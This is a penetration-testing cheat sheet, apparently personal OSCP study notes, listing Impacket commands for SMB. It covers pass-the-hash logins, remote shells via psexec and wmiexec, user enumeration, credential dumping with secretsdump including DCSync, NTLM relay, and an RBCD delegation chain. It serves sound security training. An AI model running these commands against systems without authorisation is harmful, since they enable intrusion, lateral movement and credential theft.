# Impacket Tools - SMB

## Authentication formats

```shell
<domain>/<user>:<password>@<ip>
<domain>/<user>@<ip> -hashes :<nthash>          # pass the hash
<domain>/<user>@<ip> -no-pass                   # Kerberos ticket in cache
<domain>/<user>:<password>@<ip> -k              # Kerberos
```

> Local account: use `./administrator` or `administrator` without domain. Domain account: `DOMAIN/user`.

## Remote execution

**Connect to a remote machine with a `Local Administrator` account**

```shell
impacket-psexec administrator:'<password>'@<ip>          # RemComSvc, uploads a service binary
impacket-smbexec administrator:'<password>'@<ip>         # service, no file on disk
impacket-atexec administrator:'<password>'@<ip> "whoami" # scheduled task
impacket-wmiexec administrator:'<password>'@<ip>         # WMI, no service
```

```shell
impacket-psexec -hashes :<nthash> <domain>/<user>@<ip>
impacket-wmiexec -hashes :<nthash> <domain>/<user>@<ip>
```

> Comparison and how to get a shell: [[OSCP/TTP/🛰️ Network Services/Service Enumeration & Attacks/139,445 SMB/Attacks/SMB Remote Execution|SMB Remote Execution]].

## Enumeration

```shell
impacket-samrdump <domain>/<user>:<password>@<ip>        # users via SAMR
impacket-lookupsid <domain>/<user>:<password>@<ip>       # SID → names
impacket-rpcdump <ip>                                    # RPC endpoints
impacket-smbclient <domain>/<user>:<password>@<ip>       # interactive SMB client
```

## Credential dumping

```shell
impacket-secretsdump <domain>/<user>:<password>@<ip>              # SAM + LSA + cached
impacket-secretsdump -hashes :<nthash> <domain>/<user>@<ip>
impacket-secretsdump -just-dc-user <user> <domain>/<user>:<password>@<dc-ip>   # DCSync
impacket-secretsdump -ntds ntds.dit -system SYSTEM LOCAL          # offline
```

> Domain-wide dump is an AD technique: see [[DCSync|DCSync]] and [[OSCP/TTP/🗄️ Active Directory/Credential Access/Shadow Copies|Shadow Copies]].

## Relay

```shell
impacket-ntlmrelayx -tf <targets.txt> -smb2support
impacket-ntlmrelayx -tf <targets.txt> -smb2support -c "whoami"
impacket-ntlmrelayx -tf <targets.txt> -smb2support -i
```

> Full note: [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/NTLM Relay|NTLM Relay]].

## Other useful scripts

```shell
impacket-smbclient <domain>/<user>:<password>@<ip>       # ls, get, put
impacket-smbexec <domain>/<user>:<password>@<ip>         # shell via service
impacket-getTGT <domain>/<user>:<password>               # Kerberos TGT
impacket-getST -spn <spn> -impersonate <user> <domain>/<user>:<password>   # Kerberos ST
impacket-addcomputer <domain>/<user>:<password> -computer-name '<name>' -computer-pass '<pass>'   # machine account
impacket-rbcd -delegate-to '<target>$' -delegate-from '<name>$' -action write <domain>/<user>:<password>   # RBCD
```

> `addcomputer` + `rbcd` + `getST` are one chain: [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/RBCD|RBCD]].

## Related

- [[OSCP/TTP/🛰️ Network Services/Service Enumeration & Attacks/139,445 SMB/SMB|SMB]] — main note
- [[OSCP/TTP/🛰️ Network Services/Service Enumeration & Attacks/139,445 SMB/Attacks/SMB Attacks|SMB Attacks]]
- [[OSCP/TTP/🛰️ Network Services/Service Enumeration & Attacks/139,445 SMB/Attacks/SMB Remote Execution|SMB Remote Execution]]
- [[OSCP/TTP/🛰️ Network Services/Service Enumeration & Attacks/139,445 SMB/Tools/NetExec|NetExec (nxc)]]
